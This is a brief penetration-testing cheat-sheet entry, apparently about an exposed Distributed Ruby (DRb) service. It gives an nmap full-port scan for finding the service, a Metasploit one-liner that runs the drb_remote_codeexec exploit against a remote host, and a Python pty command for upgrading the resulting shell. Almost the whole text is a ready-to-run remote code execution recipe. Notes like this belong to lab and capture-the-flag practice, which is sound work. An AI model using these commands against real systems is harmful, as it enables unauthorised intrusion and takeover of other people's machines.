Can only be detected with: `sudo nmap -sV -p- <IP>`

You can exploit it using metasploit:
`msfconsole q -x "use exploit/linux/misc/drb_remote_codeexec; set RHOST <Remote_IP>; exploit"`

To create a stable shell run: `python -c 'import pty;pty.spawn("/bin/sh")'`